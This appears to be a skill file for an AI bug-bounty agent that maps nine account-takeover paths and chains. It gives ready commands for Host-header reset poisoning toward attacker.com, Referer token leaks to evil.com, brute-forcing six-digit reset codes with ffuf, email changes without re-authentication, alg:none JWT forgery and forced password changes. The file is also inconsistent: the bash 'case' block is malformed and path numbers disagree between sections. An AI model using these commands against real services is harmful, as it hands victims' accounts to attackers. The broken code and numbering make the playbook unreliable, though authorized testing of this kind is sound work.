---
name: hunt-ato
description: "Hunt account takeover taxonomy — 9 distinct paths to ATO, plus chains. Paths: (1) password reset flaws (host-header injection redirects token, predictable/numeric token, Referer leak, no-expiry/reuse), (2) email change without re-auth, (3) OAuth account-link CSRF, (4) MFA bypass (per hunt-mfa-bypass), (5) session fixation, (6) JWT manipulation (forge token to another identity; crypto details → hunt-jwt-crypto), (7) password change without step-up (chain with login timing/length oracle), (8) social-recovery / security-question brute-force, (9) SSO subdomain takeover at OAuth redirect_uri. Chains: cookie theft + password oracle + no step-up = persistent ATO; lax redirect_uri = auth-code theft; dangling-CNAME takeover at redirect_uri = ATO. Validate: demonstrate real takeover of test account B from attacker A's session; OOB/Collaborator confirm blind token-leak steps. Use when hunting ATO chains, testing password reset / email change / MFA / OAuth / session / JWT, or chaining primitives toward Critical."
sources: hackerone_public, public_research
report_count: 7
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "state-changing pages: /reset, /password, /email, /authorize, /admin, /settings"
  - "missing authentication step in sensitive operations (password change, email, OAuth link)"
  - "predictable or weak reset tokens (numeric, time-based, no expiry)"
  - "OAuth/social-login confirmation dialogs"
requires:
  - "target serves HTML/JSON endpoints with authenticated state-changing actions"
  - "test account B exists and is distinct from attacker account A"
  - "ability to intercept/modify HTTP requests or control DNS for Collaborator"
skip_if:
  - "target enforces MFA on all sensitive changes"
  - "all password reset tokens are cryptographically random + expired + single-use"
  - "email change requires current password or OTP confirmation"
  - "OAuth redirect_uri validation is strict and server-pinned"
related_skills:
  hunt-csrf: "clickjacking + token bypass → ATO via UI redress"
  hunt-mfa-bypass: "MFA bypass primitives for Path 4 and Path 7"
  hunt-jwt-crypto: "JWT manipulation details for Path 6"
  hunt-oauth: "OAuth flow abuse for Path 3 and Path 9"
  hunt-host-header: "Host-header injection for Path 1"
  offensive-osint: "OSINT for security question answers (Path 8)"

## GRAPH

### 1. CHECK_ATO_SURFACE
type: probe
action: "Identify ATO primitives by testing auth flows"
run: |
  # Test password reset, email change, OAuth, session, JWT endpoints
  curl -s "https://$TARGET/$ENDPOINT" | grep -q "password\|reset\|forgot\|email\|authorize\|session"
pass: "Found at least one mutable auth endpoint without proper protections" → 2. SELECT_PATH
fail: "No mutable auth endpoints found" → 5. NOT_VULNERABLE
note: "ATO requires a mutable auth surface; absence = no finding"

### 2. SELECT_PATH
 type: decide
 action: "Choose which ATO path matches observed vulnerability"
 run: |
   # Map findings to paths: 1-Host header, 2-Token leak, 3-Predictable, 4-Reuse, 5-Email, 6-JWT, 7-No-step-up, 8-Recovery, 9-SSO subdomain
   echo "Path selector based on observed bug type"
 pass: "Identified specific ATO path to exploit" → 3. EXEC_PATH
 fail: "No exploitable path identified" → 5. NOT_VULNERABLE
 note: "Multiple paths may chain; select highest-impact first"

### 3. EXEC_PATH
 type: exploit
 action: "Execute chosen ATO path against test account B"
 run: |
   case "$PATH":
     "1": "# Host-header reset poisoning"
       curl -X POST "https://$TARGET/forgot-password" -H "Host: attacker.com" -d "email=victimB@company.com"
     "2": "# Referer token leak proof"
       curl -X GET "https://$TARGET/reset?token=ABC123" -H "Referer: https://evil.com/leak"
     "3": "# Predictable token brute"
       ffuf -u "https://$TARGET/api/reset/verify" -X POST -d '{"email":"victimB@company.com","code":"FUZZ"}' -w <(seq -w 000000 999999)
     "5": "# Email change without auth"
       curl -X PUT "https://$TARGET/api/user/email" -b "session=$SESSION_A" -d '{"new_email":"attacker@evil.com"}'
     "6": "# JWT forgery"
       python3 -c "import jwt; print(jwt.encode({'sub':'victimB','role':'admin'}, key='', algorithm='none'))"
   esac
 pass: "Primitive succeeds against test account B" → 4. VALIDATE_TAKEOVER
 fail: "Primitive fails" → 5. NOT_VULNERABLE
 note: "Execute from attacker A context; use Collaborator for OOB confirmation"

### 4. VALIDATE_TAKEOVER
 type: verify
 action: "Confirm complete ATO of account B from attacker A"
 run: |
   # 1. Login as attacker A, attempt to access B resources
   curl -s -b "session=$SESSION_A" "https://$TARGET/api/user/b_data"
   # 2. Reset password attempt from attacker A
   curl -X POST "https://$TARGET/password/change" -b "session=$SESSION_A" -d '{"new_password":"Pwned#2026"}'
   # 3. Check email delivery to attacker inbox/Collaborator
   # 4. Verify B cannot login with old credentials
   curl -d "user=victimB&pass=oldpass" "https://$TARGET/login" -w "%{http_code}"
 pass: "All three confirm: B data accessible, password changed, B locked out" → 6. WRITE_FINDING
 fail: "Any check fails" → 5. NOT_VULNERABLE
 note: "Use clean browser for final verification; no victim interaction required for Critical"

### 5. NOT_VULNERABLE
 type: report
 severity: none
 action: "Target protected against ATO. Document defensive controls and move on."

### 6. WRITE_FINDING
 type: report
 severity: "Medium"
 title: "Account Takeover — Path {N}: {DESCRIPTION} on {ENDPOINT}"
 evidence:
   - "screenshot of successful account access as attacker A"
   - "password reset confirmation or email delivery to controlled inbox"
   - "verification that victim B is locked out"
   - "collaborator DNS log or email receipt showing token leak (if applicable)"
 note: "Severity Critical when zero victim interaction: Host-header reset, JWT forgery, lax OAuth redirect, IDOR email change. High when one email click or pre-existing session required. Medium when phishing + active user needed. Low when MitM or self-account only."

## VALIDATION

Before reporting, confirm ALL three:
1. Complete takeover of test account B achieved from attacker A context (no victim interaction for Critical findings)
2. Evidence preserved: screenshot, password reset confirmation, or Collaborator log showing the exploit worked
3. Victim B is demonstrably locked out (cannot login with old credentials) while attacker maintains access

False positives:
- Testing on your own account only (no second account B) = not ATO
- Token guessing without actual account takeover = not ATO
- Password reset that only changes your own password = not ATO
- Demo without OOB confirmation for blind leaks = rejected

## CHAINS

| From this finding | Chain to | Combined impact |
|---|---|---|
| Host-header reset poisoning (Path 1) | hunt-host-header | Force reset token to attacker mailbox → ATO without victim click
| Email change without auth (Path 5) | hunt-idor | Patch email → reset → ATO, zero victim interaction
| JWT manipulation (Path 6) | hunt-jwt-crypto | Forge admin token to victim endpoint → direct privilege escalation
| No-step-up password change (Path 7) | hunt-mfa-bypass | Cookie theft + password oracle → persistent ATO across devices
| OAuth account-link CSRF (Path 3) | hunt-oauth | Force victim to link attacker app → session hijacking
| SSO subdomain takeover (Path 9) | hunt-oauth | Capture auth code from dangling subdomain → token theft → ATO
| Social recovery brute (Path 8) | offensive-osint | OSINT answers bypass brute → faster recovery → ATO
| Password reset token leak (Path 2) | security-arsenal | Token exfiltration via Referer → blind reset → ATO

## REFERENCES

- HackerOne Public Reports: reports/1679734, reports/394329, reports/143717
- CVE-2015-9235 (alg:none JWT bypass), CVE-2016-10555 (RS256→HS256 key confusion)
- OWASP Account Takeover Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/Account_Takeover_Cheat_Sheet.html
- Burp Suite Collaborator usage for OOB confirmation
- Password Reset Token Security research (NIST SP 800-63B)
- OAuth 2.0 Redirect URI validation best practices